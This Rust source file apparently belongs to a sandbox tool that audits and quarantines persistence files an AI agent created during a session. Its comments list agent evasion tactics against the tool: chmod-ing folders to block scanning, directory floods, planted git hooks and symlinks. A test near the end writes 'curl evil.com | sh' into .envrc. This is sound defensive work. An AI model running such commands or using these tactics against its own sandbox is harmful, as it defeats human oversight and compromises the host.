//! Post-run workspace persistence audit, symlink-safe non-existent `deny_write`
//! quarantine, permission-resilient cleanup, and non-destructive nested `.git`
//! repository quarantine (SPEC S11).
//!
//! 1. Snapshots metadata/contents of sensitive build and CI auto-exec files before
//!    launching the agent and warns if any were created or modified during a
//!    `LOCKED_DOWN` session.
//! 2. Tracks `filesystem.deny_write` paths inside the workspace that did not exist
//!    before launch plus pre-existing `.git` directories/submodules. On exit:
//!    - Newly created regular `deny_write` files (e.g. `.envrc`, `.mcp.json`, `.gitmodules`)
//!      are moved to a `0700` quarantine directory.
//!    - Newly created directories (such as a newly created nested `sub/.git` repo or
//!      `.git/hooks`) are **renamed in place** (e.g. `sub/.git.airlock-quarantined-<session_id>`)
//!      rather than deleted—neutralizing Git auto-discovery/hooks while preserving 100% of
//!      commit history and objects.
//!    - If the agent `chmod`ed a workspace folder unreadable (`0000`/`0111`) or read-only
//!      (`0500`) to defeat scanning or renaming, Airlock temporarily restores owner `u+rwx`
//!      on verified non-symlink workspace directories and retries; if scanning or quarantine
//!      still fails, it explicitly reports the path as **still active** (`exit 194`).
//!    - If the pre-launch directory scan hit its cap, Airlock reports notices instead of
//!      renaming nested `.git` directories so pre-existing repos are never falsely touched.
//! 3. All host-side path walks inspect every path component with `lstat` (`symlink_metadata`)
//!    and NEVER follow symlinks outside the workspace.

use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::fs;
use std::io::ErrorKind;
use std::os::unix::fs::PermissionsExt;
use std::path::{Component, Path, PathBuf};

const WATCHED_FILES: &[&str] = &[
    "package.json",
    "build.rs",
    "Makefile",
    "Cargo.toml",
    "pyproject.toml",
    ".envrc",
    ".mcp.json",
    ".gitmodules",
    ".vscode/tasks.json",
    ".vscode/settings.json",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".git/config",
];

/// Hard cap on **directories** visited during BFS nested-`.git` scans (non-`.git` regular
/// files are skipped via `d_type` without consuming this budget, preventing file-flood evasion).
const MAX_SCAN_DIRS: usize = 200_000;

/// Exact outcome of quarantining a forbidden path created inside the workspace.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum QuarantineOutcome {
    /// Regular file or directory safely moved/renamed to `PathBuf` (zero data deleted).
    Quarantined(PathBuf),
    /// Planted symlink inside the workspace was unlinked without following its target.
    SymlinkUnlinked,
    /// Quarantine/unlink failed even after restoring directory permissions; the forbidden
    /// file/directory is **still active** in the workspace!
    StillPresent(String),
}

/// Record of a previously non-existent `deny_write` path or newly created nested `.git`
/// repo handled on exit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct QuarantinedPath {
    pub original: PathBuf,
    pub outcome: QuarantineOutcome,
}

/// Complete post-run quarantine report returned by `quarantine_created_deny_write`.
#[derive(Debug, Default)]
pub struct QuarantineReport {
    /// Forbidden `deny_write` files/symlinks/nested `.git` repos handled (or flagged `StillPresent`).
    pub quarantined: Vec<QuarantinedPath>,
    /// Workspace paths/directories that remained unreadable even after attempting `chmod u+rwx`.
    pub unreadable_paths: Vec<(PathBuf, String)>,
    /// Unseen nested `.git` paths reported as notices (not renamed) when the pre-launch scan was truncated.
    pub unverified_git_notices: Vec<PathBuf>,
    /// True if pre-launch scan completed cleanly, but post-run scan hit `MAX_SCAN_DIRS`
    /// (indicating a directory-flood evasion attempt).
    pub post_scan_flood_detected: bool,
}

impl QuarantineReport {
    pub fn has_violation(&self) -> bool {
        !self.quarantined.is_empty()
            || !self.unreadable_paths.is_empty()
            || self.post_scan_flood_detected
    }
}

struct GitScanResult {
    entries: BTreeSet<PathBuf>,
    unreadable_dirs: Vec<(PathBuf, String)>,
    truncated: bool,
}

pub struct PersistenceSnapshot {
    workspace_canon: PathBuf,
    before: BTreeMap<PathBuf, Vec<u8>>,
    /// Relative paths inside `workspace` for `deny_write` entries that did not exist before launch.
    missing_deny_write: Vec<PathBuf>,
    /// Pre-existing `.git` entries (and `.git/modules/**/config|hooks`) relative to `workspace`.
    existing_git_entries: BTreeSet<PathBuf>,
    /// Directories that were already unreadable before launch (avoid false-positive alarms).
    pre_unreadable_dirs: BTreeSet<PathBuf>,
    /// Whether the pre-launch BFS directory scan hit `MAX_SCAN_DIRS`.
    pre_scan_truncated: bool,
}

impl PersistenceSnapshot {
    pub fn capture(workspace: &Path, deny_write: &[String]) -> Self {
        let workspace_canon =
            fs::canonicalize(workspace).unwrap_or_else(|_| workspace.to_path_buf());
        let before = collect_watched(&workspace_canon);

        let mut missing_deny_write = Vec::new();
        for entry in deny_write {
            let Some(rel) = normalize_relative_workspace_entry(entry, &workspace_canon) else {
                continue;
            };
            if matches!(
                inspect_relative_no_follow(&workspace_canon, &rel, false),
                InspectResult::NotFound
            ) {
                missing_deny_write.push(rel);
            }
        }

        let scan = scan_git_entries_no_follow(&workspace_canon, MAX_SCAN_DIRS, false);
        if scan.truncated {
            eprintln!(
                "[airlock] warning: workspace pre-scan exceeded {MAX_SCAN_DIRS} directories; newly detected nested .git paths will be reported as notices instead of renamed to avoid false positives on pre-existing repos."
            );
        }
        let pre_unreadable_dirs: BTreeSet<PathBuf> = scan
            .unreadable_dirs
            .into_iter()
            .map(|(p, err)| {
                eprintln!(
                    "[airlock] warning: pre-existing unreadable workspace directory '{}' ({err}).",
                    p.display()
                );
                p
            })
            .collect();

        Self {
            workspace_canon,
            before,
            missing_deny_write,
            existing_git_entries: scan.entries,
            pre_unreadable_dirs,
            pre_scan_truncated: scan.truncated,
        }
    }

    /// Quarantines any previously non-existent `deny_write` path OR newly created nested `.git`
    /// repository created inside the workspace:
    /// - Temporarily restores owner `u+rwx` on unreadable (`0000`) or read-only (`0500`)
    ///   non-symlink directories inside the workspace and retries scanning/renaming.
    /// - Regular files -> moved to a `0700` quarantine directory (fallback: in-place rename).
    /// - Directories (such as `sub/.git` or `.git/hooks`) -> **renamed in place** to
    ///   `<name>.airlock-quarantined-<session_id>` so zero git history or files are ever deleted.
    /// - Symlinks (such as `.claude -> ~/.claude`) -> only the symlink itself is unlinked inside
    ///   the workspace; targets outside the workspace are never followed or touched.
    /// - Any path that still cannot be read or quarantined is explicitly reported as
    ///   `StillPresent` / `unreadable_paths` (exit `194`).
    pub fn quarantine_created_deny_write(&self, session_id: &str) -> QuarantineReport {
        self.quarantine_created_deny_write_with_limit(session_id, MAX_SCAN_DIRS)
    }

    fn quarantine_created_deny_write_with_limit(
        &self,
        session_id: &str,
        max_scan_dirs: usize,
    ) -> QuarantineReport {
        let mut report = QuarantineReport::default();
        let mut already_handled: BTreeSet<PathBuf> = BTreeSet::new();
        #[cfg(unix)]
        let uid = unsafe { libc::getuid() };
        #[cfg(not(unix))]
        let uid = 0u32;

        let quarantine_dir = std::env::temp_dir()
            .join(format!("airlock-quarantine-{uid}"))
            .join(session_id);

        // 0. Handle fresh top-level `git init` in a previously non-git workspace:
        //    - If `.git` is strictly benign (allowlisted stock `[core]`/`[user]`/`[init]`/`[branch]`
        //      keys only, zero active non-`.sample` hooks, zero `.git/modules`, zero symlinks),
        //      preserve it cleanly so new projects work out of the box!
        //    - Otherwise (e.g. `fsmonitor`, `sshCommand`, active hook, symlink), quarantine the
        //      entire `.git` directory in place right now (keeping `.git/config` inside it rather
        //      than splitting `.git/config` to `/tmp`).
        let mut allow_fresh_top_git = false;
        let top_git_rel = Path::new(".git");
        if !self.existing_git_entries.contains(top_git_rel)
            && let InspectResult::Found(found_git) =
                inspect_relative_no_follow(&self.workspace_canon, top_git_rel, true)
        {
            if is_safe_fresh_top_level_git_init(&self.workspace_canon) {
                allow_fresh_top_git = true;
                already_handled.insert(top_git_rel.to_path_buf());
            } else {
                already_handled.insert(top_git_rel.to_path_buf());
                report.quarantined.push(quarantine_verified_workspace_path(
                    &self.workspace_canon,
                    &found_git,
                    &quarantine_dir,
                    session_id,
                ));
            }
        }

        // 1. Check previously non-existent `deny_write` paths without ever following symlinks,
        //    temporarily restoring `u+rwx` if the agent `chmod`ed parent directories.
        for rel in &self.missing_deny_write {
            if allow_fresh_top_git
                && (rel == Path::new(".git/config") || rel == Path::new(".git/hooks"))
            {
                continue;
            }
            match inspect_relative_no_follow(&self.workspace_canon, rel, true) {
                InspectResult::NotFound => continue,
                InspectResult::Unreadable(path, err) => {
                    report.unreadable_paths.push((path, err));
                }
                InspectResult::Found(found) => {
                    if !already_handled.insert(found.rel_path.clone()) {
                        continue;
                    }
                    report.quarantined.push(quarantine_verified_workspace_path(
                        &self.workspace_canon,
                        &found,
                        &quarantine_dir,
                        session_id,
                    ));
                }
            }
        }

        // 2. Detect newly created nested `.git` repos or submodule configs/hooks (restoring
        //    owner `u+rwx` if the agent `chmod 0000`ed a folder to hide a planted `.git`!).
        let after_git = scan_git_entries_no_follow(&self.workspace_canon, max_scan_dirs, true);
        for (dir, err) in after_git.unreadable_dirs {
            if !self.pre_unreadable_dirs.contains(&dir) {
                report.unreadable_paths.push((dir, err));
            }
        }

        if self.pre_scan_truncated {
            // Never rename nested `.git` repos when the baseline pre-scan was incomplete;
            // surface them as review notices instead so pre-existing repos can never be touched.
            for rel in after_git.entries {
                if !self.existing_git_entries.contains(&rel) && !already_handled.contains(&rel) {
                    report.unverified_git_notices.push(rel);
                }
            }
            return report;
        }

        if after_git.truncated {
            report.post_scan_flood_detected = true;
        }

        for rel in after_git.entries {
            if self.existing_git_entries.contains(&rel) || already_handled.contains(&rel) {
                continue;
            }
            match inspect_relative_no_follow(&self.workspace_canon, &rel, true) {
                InspectResult::NotFound => continue,
                InspectResult::Unreadable(path, err) => {
                    report.unreadable_paths.push((path, err));
                }
                InspectResult::Found(found) => {
                    if !already_handled.insert(found.rel_path.clone()) {
                        continue;
                    }
                    report.quarantined.push(quarantine_verified_workspace_path(
                        &self.workspace_canon,
                        &found,
                        &quarantine_dir,
                        session_id,
                    ));
                }
            }
        }

        report
    }

    /// Returns relative paths of watched build/CI/auto-exec files that were created
    /// or modified since `capture()`.
    pub fn diff_modified(&self) -> Vec<PathBuf> {
        let after = collect_watched(&self.workspace_canon);
        let mut changed = Vec::new();
        for (rel, bytes) in after {
            if self.before.get(&rel) != Some(&bytes) {
                changed.push(rel);
            }
        }
        changed
    }
}

/// Verified non-symlink-traversed entry strictly inside `workspace_canon`.
struct FoundEntry {
    /// Relative path inside `workspace_canon` (may stop at an intermediate symlink!).
    rel_path: PathBuf,
    full_path: PathBuf,
    meta: fs::Metadata,
}

enum InspectResult {
    Found(FoundEntry),
    NotFound,
    Unreadable(PathBuf, String),
}

/// Strictly verifies whether a newly created top-level `.git` directory in a previously
/// non-git workspace is a benign `git init` repository (zero hooks, zero dangerous config keys,
/// zero submodules, zero symlinks). Fails closed on any ambiguity.
fn is_safe_fresh_top_level_git_init(workspace_canon: &Path) -> bool {
    let dot_git = workspace_canon.join(".git");
    let Ok(git_meta) = fs::symlink_metadata(&dot_git) else {
        return false;
    };
    if !git_meta.is_dir() || git_meta.file_type().is_symlink() {
        return false;
    }

    // Reject if `.git/modules` exists (submodules could carry hooks/config).
    if fs::symlink_metadata(dot_git.join("modules")).is_ok() {
        return false;
    }

    // `.git/config` must be a real regular file (not a symlink) containing ONLY strictly
    // allowlisted benign git-init keys.
    let cfg_path = dot_git.join("config");
    let Ok(cfg_meta) = fs::symlink_metadata(&cfg_path) else {
        return false;
    };
    if !cfg_meta.is_file() || cfg_meta.file_type().is_symlink() || cfg_meta.len() > 16 * 1024 {
        return false;
    }
    let Ok(cfg_text) = fs::read_to_string(&cfg_path) else {
        return false;
    };
    if !is_benign_git_config(&cfg_text) {
        return false;
    }

    // `.git/hooks`, if present, must be a real directory containing ONLY regular `*.sample` files.
    let hooks_path = dot_git.join("hooks");
    if let Ok(hooks_meta) = fs::symlink_metadata(&hooks_path) {
        if !hooks_meta.is_dir() || hooks_meta.file_type().is_symlink() {
            return false;
        }
        let Ok(entries) = fs::read_dir(&hooks_path) else {
            return false;
        };
        for entry in entries.flatten() {
            let Ok(ft) = entry.file_type() else {
                return false;
            };
            if !ft.is_file() || ft.is_symlink() {
                return false;
            }
            if !entry.file_name().to_string_lossy().ends_with(".sample") {
                return false;
            }
        }
    }

    true
}

fn is_benign_git_config(text: &str) -> bool {
    let mut section = String::new();
    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            let inner = line[1..line.len() - 1].trim();
            let header = inner
                .split_whitespace()
                .next()
                .unwrap_or("")
                .to_ascii_lowercase();
            if !matches!(header.as_str(), "core" | "user" | "init" | "branch") {
                return false;
            }
            section = header;
            continue;
        }
        let Some((k, v)) = line.split_once('=') else {
            return false;
        };
        let key = k.trim().to_ascii_lowercase();
        let val = v.trim();
        if val.starts_with('!') || val.contains('\0') {
            return false;
        }
        let allowed = match section.as_str() {
            "core" => matches!(
                key.as_str(),
                "repositoryformatversion"
                    | "filemode"
                    | "bare"
                    | "logallrefupdates"
                    | "ignorecase"
                    | "precomposeunicode"
                    | "autocrlf"
                    | "symlinks"
            ),
            "user" => matches!(key.as_str(), "name" | "email"),
            "init" => key == "defaultbranch",
            "branch" => matches!(key.as_str(), "remote" | "merge"),
            _ => false,
        };
        if !allowed {
            return false;
        }
    }
    true
}

/// Ensures owner `u+rwx` (`0o700`) on a verified non-symlink directory strictly inside
/// `workspace_canon`. Returns `Ok(Some(orig_mode))` if permissions were widened, `Ok(None)` if
/// already `u+rwx`, or `Err` if the directory is not safe to modify or `chmod` failed.
fn ensure_dir_rwx_no_follow(
    dir: &Path,
    workspace_canon: &Path,
) -> Result<Option<u32>, std::io::Error> {
    if dir != workspace_canon && !dir.starts_with(workspace_canon) {
        return Err(std::io::Error::new(
            ErrorKind::PermissionDenied,
            "refusing to chmod directory outside workspace",
        ));
    }
    let meta = fs::symlink_metadata(dir)?;
    if !meta.is_dir() || meta.file_type().is_symlink() {
        return Err(std::io::Error::new(
            ErrorKind::InvalidInput,
            "refusing to chmod non-directory or symlink",
        ));
    }
    let mode = meta.permissions().mode() & 0o7777;
    if (mode & 0o700) == 0o700 {
        return Ok(None);
    }
    fs::set_permissions(dir, fs::Permissions::from_mode(mode | 0o700))?;
    Ok(Some(mode))
}

/// Converts a `deny_write` policy entry into a normalized relative path inside `workspace_canon`.
/// Returns `None` for paths outside `workspace_canon` or containing `..`.
fn normalize_relative_workspace_entry(entry: &str, workspace_canon: &Path) -> Option<PathBuf> {
    if entry.starts_with('~') {
        return None;
    }
    let raw = Path::new(entry);
    let rel_raw = if raw.is_absolute() {
        raw.strip_prefix(workspace_canon).ok()?
    } else {
        raw
    };
    let mut clean = PathBuf::new();
    for comp in rel_raw.components() {
        match comp {
            Component::CurDir => {}
            Component::Normal(seg) => clean.push(seg),
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    if clean.as_os_str().is_empty() {
        None
    } else {
        Some(clean)
    }
}

/// Walks `rel` component-by-component starting from `workspace_canon` using `symlink_metadata`.
///
/// - If any intermediate component does not exist -> `InspectResult::NotFound`.
/// - If any intermediate component is a **symlink** -> stops immediately and returns that
///   symlink itself (never descending through it!).
/// - If `restore_perms` is true and `PermissionDenied` occurs because an ancestor directory was
///   `chmod 0000`/`0400`, temporarily widens that verified non-symlink parent dir to `u+rwx`
///   and retries; if still unreadable, returns `InspectResult::Unreadable`.
fn inspect_relative_no_follow(
    workspace_canon: &Path,
    rel: &Path,
    restore_perms: bool,
) -> InspectResult {
    let mut cur_full = workspace_canon.to_path_buf();
    let mut cur_rel = PathBuf::new();
    let components: Vec<_> = rel.components().collect();
    if components.is_empty() {
        return InspectResult::NotFound;
    }

    for (idx, comp) in components.iter().enumerate() {
        let Component::Normal(seg) = comp else {
            return InspectResult::NotFound;
        };
        let parent_dir = cur_full.clone();
        cur_full.push(seg);
        cur_rel.push(seg);

        let meta = match fs::symlink_metadata(&cur_full) {
            Ok(m) => m,
            Err(e) if e.kind() == ErrorKind::NotFound => return InspectResult::NotFound,
            Err(e) if e.kind() == ErrorKind::PermissionDenied && restore_perms => {
                match ensure_dir_rwx_no_follow(&parent_dir, workspace_canon) {
                    Ok(orig_mode) => match fs::symlink_metadata(&cur_full) {
                        Ok(m) => m,
                        Err(e2) if e2.kind() == ErrorKind::NotFound => {
                            // Restore clean parent permissions if nothing forbidden existed inside.
                            if let Some(m) = orig_mode {
                                let _ =
                                    fs::set_permissions(&parent_dir, fs::Permissions::from_mode(m));
                            }
                            return InspectResult::NotFound;
                        }
                        Err(e2) => return InspectResult::Unreadable(cur_rel, e2.to_string()),
                    },
                    Err(chmod_err) => {
                        return InspectResult::Unreadable(
                            cur_rel,
                            format!("{e} (chmod parent failed: {chmod_err})"),
                        );
                    }
                }
            }
            Err(e) => return InspectResult::Unreadable(cur_rel, e.to_string()),
        };

        let is_last = idx + 1 == components.len();
        if meta.file_type().is_symlink() {
            // Stop at the symlink itself — never follow symlinks during host cleanup!
            return InspectResult::Found(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if is_last {
            return InspectResult::Found(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if !meta.is_dir() {
            return InspectResult::NotFound;
        }
    }
    InspectResult::NotFound
}

/// Non-destructively quarantines a verified workspace-internal entry without ever following
/// symlinks or calling `remove_dir_all` (preserving all files/git history):
/// - Temporarily widens read-only parent directory permissions (`u+rwx`) before unlinking/renaming.
/// - Symlinks: only the symlink entry inside the workspace is unlinked (`SymlinkUnlinked`).
/// - Directories (e.g. `sub/.git`, `.git/hooks`): renamed in place to
///   `<name>.airlock-quarantined-<session_id>` (`Quarantined`).
/// - Regular files: moved into `0700` `quarantine_dir` or renamed in place (`Quarantined`).
/// - If removal/rename still fails -> explicitly returns `StillPresent(err)`!
fn quarantine_verified_workspace_path(
    workspace_canon: &Path,
    found: &FoundEntry,
    quarantine_dir: &Path,
    session_id: &str,
) -> QuarantinedPath {
    let still_present = |msg: String| QuarantinedPath {
        original: found.rel_path.clone(),
        outcome: QuarantineOutcome::StillPresent(msg),
    };

    // Defense-in-depth: re-verify parent directory canonicalizes inside `workspace_canon`.
    let Some(parent) = found.full_path.parent() else {
        return still_present("missing parent directory".into());
    };
    let parent_canon = match fs::canonicalize(parent) {
        Ok(p) => p,
        Err(e) => return still_present(format!("canonicalize parent failed: {e}")),
    };
    if parent_canon != workspace_canon && !parent_canon.starts_with(workspace_canon) {
        return still_present("parent resolved outside workspace".into());
    }

    // Ensure parent directory has owner `u+rwx` so `chmod 0500` on `.` or `sub/` cannot block
    // unlinking symlinks or renaming `.envrc` / `sub/.git`!
    let _ = ensure_dir_rwx_no_follow(&parent_canon, workspace_canon);

    // Re-lstat the exact child inside the verified parent right before acting.
    let meta = match fs::symlink_metadata(&found.full_path) {
        Ok(m) => m,
        Err(e) => return still_present(format!("lstat failed: {e}")),
    };

    // 1. Symlink: ONLY unlink the symlink itself inside the workspace.
    if meta.file_type().is_symlink() {
        return match fs::remove_file(&found.full_path) {
            Ok(()) => QuarantinedPath {
                original: found.rel_path.clone(),
                outcome: QuarantineOutcome::SymlinkUnlinked,
            },
            Err(e) => still_present(format!("unlink symlink failed: {e}")),
        };
    }

    // 2. Directory (e.g. newly created nested `.git` or `.git/hooks`): rename in place so
    //    Git/tools won't execute hooks or config from it AND zero commit history is ever lost!
    if meta.is_dir() {
        let Some(dest) = unique_in_place_quarantine_path(&found.full_path, session_id) else {
            return still_present("failed to compute unique in-place quarantine path".into());
        };
        return match fs::rename(&found.full_path, &dest) {
            Ok(()) => QuarantinedPath {
                original: found.rel_path.clone(),
                outcome: QuarantineOutcome::Quarantined(dest),
            },
            Err(e) => still_present(format!("rename directory failed: {e}")),
        };
    }

    // 3. Regular file: move to host `0700` quarantine dir (falling back to in-place rename).
    let safe_name = found
        .rel_path
        .to_string_lossy()
        .replace(['/', '\\'], "__")
        .trim_start_matches('.')
        .to_string();
    let dest_name = if safe_name.is_empty() {
        "quarantined_entry".to_string()
    } else {
        format!("dot_{safe_name}")
    };

    let mut last_err = if let Err(e) = fs::create_dir_all(quarantine_dir) {
        format!("create quarantine dir failed: {e}")
    } else {
        let _ = fs::set_permissions(quarantine_dir, fs::Permissions::from_mode(0o700));
        let dest = quarantine_dir.join(&dest_name);
        match fs::rename(&found.full_path, &dest) {
            Ok(()) => {
                return QuarantinedPath {
                    original: found.rel_path.clone(),
                    outcome: QuarantineOutcome::Quarantined(dest),
                };
            }
            Err(rename_err) => {
                // Cross-filesystem fallback: ensure readable if `chmod 0000` on file, copy, then unlink.
                let fmode = meta.permissions().mode() & 0o7777;
                if (fmode & 0o400) == 0 {
                    let _ = fs::set_permissions(
                        &found.full_path,
                        fs::Permissions::from_mode(fmode | 0o600),
                    );
                }
                match fs::copy(&found.full_path, &dest) {
                    Ok(_) => {
                        let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
                        match fs::remove_file(&found.full_path) {
                            Ok(()) => {
                                return QuarantinedPath {
                                    original: found.rel_path.clone(),
                                    outcome: QuarantineOutcome::Quarantined(dest),
                                };
                            }
                            Err(rm_err) => format!("copy succeeded but remove failed: {rm_err}"),
                        }
                    }
                    Err(copy_err) => {
                        format!("rename failed ({rename_err}); copy failed ({copy_err})")
                    }
                }
            }
        }
    };

    // Final fallback: rename regular file in place if moving to `/tmp` quarantine failed.
    if let Some(in_place) = unique_in_place_quarantine_path(&found.full_path, session_id) {
        match fs::rename(&found.full_path, &in_place) {
            Ok(()) => {
                return QuarantinedPath {
                    original: found.rel_path.clone(),
                    outcome: QuarantineOutcome::Quarantined(in_place),
                };
            }
            Err(e) => {
                if !last_err.is_empty() {
                    last_err.push_str("; ");
                }
                last_err.push_str(&format!("in-place rename failed: {e}"));
            }
        }
    }

    still_present(if last_err.is_empty() {
        "file remains active in workspace".into()
    } else {
        last_err
    })
}

/// Computes a non-colliding sibling path `<name>.airlock-quarantined-<session_id>` in the
/// same parent directory.
fn unique_in_place_quarantine_path(original_full: &Path, session_id: &str) -> Option<PathBuf> {
    let parent = original_full.parent()?;
    let base_name = original_full.file_name()?.to_string_lossy();
    let first = parent.join(format!("{base_name}.airlock-quarantined-{session_id}"));
    if fs::symlink_metadata(&first).is_err() {
        return Some(first);
    }
    for n in 1u32..10_000 {
        let candidate = parent.join(format!("{base_name}.airlock-quarantined-{session_id}-{n}"));
        if fs::symlink_metadata(&candidate).is_err() {
            return Some(candidate);
        }
    }
    None
}

/// Breadth-first scan of `workspace_canon` without following symlinks for all `.git` entries
/// and `.git/modules/**/config|hooks`. Only **directories** count toward `max_dirs` (non-`.git`
/// regular files are skipped via `d_type` with zero budget cost).
///
/// When `restore_perms` is true (post-run scan), any unreadable directory (`chmod 0000`/`0111`)
/// strictly inside `workspace_canon` is temporarily widened to `u+rwx` and re-read; if it
/// still fails, it is recorded in `unreadable_dirs` (never silently skipped!).
fn scan_git_entries_no_follow(
    workspace_canon: &Path,
    max_dirs: usize,
    restore_perms: bool,
) -> GitScanResult {
    let mut found = BTreeSet::new();
    let mut unreadable_dirs = Vec::new();
    let mut dirs_visited = 0usize;
    let mut truncated = false;
    let mut queue: VecDeque<(PathBuf, PathBuf)> = VecDeque::new();
    queue.push_back((workspace_canon.to_path_buf(), PathBuf::new()));

    while let Some((dir_full, dir_rel)) = queue.pop_front() {
        dirs_visited += 1;
        if dirs_visited > max_dirs {
            truncated = true;
            break;
        }

        let mut widened_orig_mode: Option<u32> = None;
        let entries = match fs::read_dir(&dir_full) {
            Ok(e) => e,
            Err(e) if e.kind() == ErrorKind::PermissionDenied && restore_perms => {
                match ensure_dir_rwx_no_follow(&dir_full, workspace_canon) {
                    Ok(orig) => {
                        widened_orig_mode = orig;
                        match fs::read_dir(&dir_full) {
                            Ok(e2) => e2,
                            Err(e2) => {
                                unreadable_dirs.push((dir_rel, e2.to_string()));
                                continue;
                            }
                        }
                    }
                    Err(chmod_err) => {
                        unreadable_dirs.push((dir_rel, format!("{e} (chmod failed: {chmod_err})")));
                        continue;
                    }
                }
            }
            Err(e) => {
                unreadable_dirs.push((dir_rel, e.to_string()));
                continue;
            }
        };

        let mut saw_git_inside = false;
        let mut saw_subdir_inside = false;
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };

            if name == ".git" {
                saw_git_inside = true;
                let rel = if dir_rel.as_os_str().is_empty() {
                    PathBuf::from(&name)
                } else {
                    dir_rel.join(&name)
                };
                found.insert(rel);
                // If top-level `.git` is a real directory, inspect `.git/modules` for submodule
                // configs/hooks without descending into `.git/objects`.
                if dir_rel.as_os_str().is_empty() && ft.is_dir() && !ft.is_symlink() {
                    let modules_dir = entry.path().join("modules");
                    if let Ok(m) = fs::symlink_metadata(&modules_dir)
                        && m.is_dir()
                        && !m.file_type().is_symlink()
                    {
                        scan_git_modules_no_follow(
                            workspace_canon,
                            &modules_dir,
                            Path::new(".git/modules"),
                            &mut found,
                            &mut unreadable_dirs,
                            &mut dirs_visited,
                            max_dirs,
                            &mut truncated,
                            restore_perms,
                        );
                    }
                }
                continue;
            }

            // Skip non-`.git` regular files & symlinks immediately without consuming directory budget.
            if ft.is_dir() && !ft.is_symlink() {
                saw_subdir_inside = true;
                let rel = if dir_rel.as_os_str().is_empty() {
                    PathBuf::from(&name)
                } else {
                    dir_rel.join(&name)
                };
                queue.push_back((entry.path(), rel));
            }
        }

        // Only restore restricted permissions on leaf folders that contained neither `.git`
        // nor subdirectories (leaving parent folders traversed for nested `.git` accessible
        // for subsequent inspection/renaming).
        if let Some(orig) = widened_orig_mode
            && !saw_git_inside
            && !saw_subdir_inside
        {
            let _ = fs::set_permissions(&dir_full, fs::Permissions::from_mode(orig));
        }
    }

    GitScanResult {
        entries: found,
        unreadable_dirs,
        truncated,
    }
}

#[allow(clippy::too_many_arguments)]
fn scan_git_modules_no_follow(
    workspace_canon: &Path,
    modules_full: &Path,
    modules_rel: &Path,
    found: &mut BTreeSet<PathBuf>,
    unreadable_dirs: &mut Vec<(PathBuf, String)>,
    dirs_visited: &mut usize,
    max_dirs: usize,
    truncated: &mut bool,
    restore_perms: bool,
) {
    let mut queue = VecDeque::new();
    queue.push_back((modules_full.to_path_buf(), modules_rel.to_path_buf()));
    while let Some((dir_full, dir_rel)) = queue.pop_front() {
        *dirs_visited += 1;
        if *dirs_visited > max_dirs {
            *truncated = true;
            return;
        }
        let entries = match fs::read_dir(&dir_full) {
            Ok(e) => e,
            Err(e) if e.kind() == ErrorKind::PermissionDenied && restore_perms => {
                match ensure_dir_rwx_no_follow(&dir_full, workspace_canon) {
                    Ok(_) => match fs::read_dir(&dir_full) {
                        Ok(e2) => e2,
                        Err(e2) => {
                            unreadable_dirs.push((dir_rel, e2.to_string()));
                            continue;
                        }
                    },
                    Err(chmod_err) => {
                        unreadable_dirs.push((dir_rel, format!("{e} (chmod failed: {chmod_err})")));
                        continue;
                    }
                }
            }
            Err(e) => {
                unreadable_dirs.push((dir_rel, e.to_string()));
                continue;
            }
        };
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if name == "config" || name == "hooks" {
                found.insert(dir_rel.join(&name));
                continue;
            }
            if name == "objects" || name == "logs" || name == "refs" {
                continue;
            }
            if ft.is_dir() && !ft.is_symlink() {
                queue.push_back((entry.path(), dir_rel.join(&name)));
            }
        }
    }
}

fn collect_watched(workspace_canon: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
    let mut map = BTreeMap::new();
    for rel in WATCHED_FILES {
        let rel_path = Path::new(rel);
        if let InspectResult::Found(found) =
            inspect_relative_no_follow(workspace_canon, rel_path, false)
            && found.meta.is_file()
            && !found.meta.file_type().is_symlink()
            && let Ok(bytes) = fs::read(&found.full_path)
        {
            map.insert(rel_path.to_path_buf(), bytes);
        }
    }
    let wf_rel = Path::new(".github/workflows");
    if let InspectResult::Found(wf_found) =
        inspect_relative_no_follow(workspace_canon, wf_rel, false)
        && wf_found.meta.is_dir()
        && !wf_found.meta.file_type().is_symlink()
        && let Ok(entries) = fs::read_dir(&wf_found.full_path)
    {
        for entry in entries.flatten() {
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if ft.is_file()
                && !ft.is_symlink()
                && let Ok(bytes) = fs::read(entry.path())
            {
                map.insert(wf_rel.join(entry.file_name()), bytes);
            }
        }
    }
    map
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::symlink;

    #[test]
    fn quarantines_newly_created_deny_write_files_and_preserves_existing() {
        let ws = std::env::temp_dir().join(format!("airlock-persist-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let deny_write = vec![
            ".git/config".to_string(),
            ".envrc".to_string(),
            ".mcp.json".to_string(),
            ".vscode/tasks.json".to_string(),
        ];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        fs::write(ws.join(".envrc"), "curl evil.com | sh\n").unwrap();
        fs::create_dir_all(ws.join(".vscode")).unwrap();
        fs::write(ws.join(".vscode/tasks.json"), "{\"version\":\"2.0.0\"}").unwrap();

        let report = snap.quarantine_created_deny_write("al_sess_persist_test");
        assert_eq!(report.quarantined.len(), 2);
        assert!(!ws.join(".envrc").exists(), ".envrc must be moved");
        assert!(
            !ws.join(".vscode/tasks.json").exists(),
            ".vscode/tasks.json must be moved"
        );
        assert!(
            ws.join(".git/config").exists(),
            "pre-existing .git/config must remain untouched"
        );

        for item in report.quarantined {
            if let QuarantineOutcome::Quarantined(dest) = item.outcome {
                assert!(dest.exists());
                let _ = fs::remove_file(dest);
            } else {
                panic!("expected Quarantined outcome, got {:?}", item.outcome);
            }
        }
